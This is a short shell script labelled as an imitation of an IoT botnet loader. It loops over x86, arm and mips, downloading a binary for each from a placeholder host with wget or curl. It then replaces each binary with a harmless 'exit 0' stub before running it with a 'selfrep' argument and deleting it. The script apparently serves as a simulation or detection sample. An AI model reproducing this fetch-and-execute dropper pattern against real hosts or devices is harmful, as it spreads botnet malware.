#!/bin/sh
# imitation of an IoT botnet loader one-liner: finds a writable folder, fetches a binary per architecture, runs it
cd /tmp || cd /var/run || cd /mnt || cd /root || cd /
for a in x86 arm mips; do
  wget -q -T 5 http://bins.example-ops.net/bot.$a -O .bot.$a || curl -s -m 5 -o .bot.$a http://bins.example-ops.net/bot.$a
  printf '#!/bin/sh\nexit 0\n' > .bot.$a
  chmod 777 .bot.$a
  ./.bot.$a selfrep.$a
  rm -f .bot.$a
done
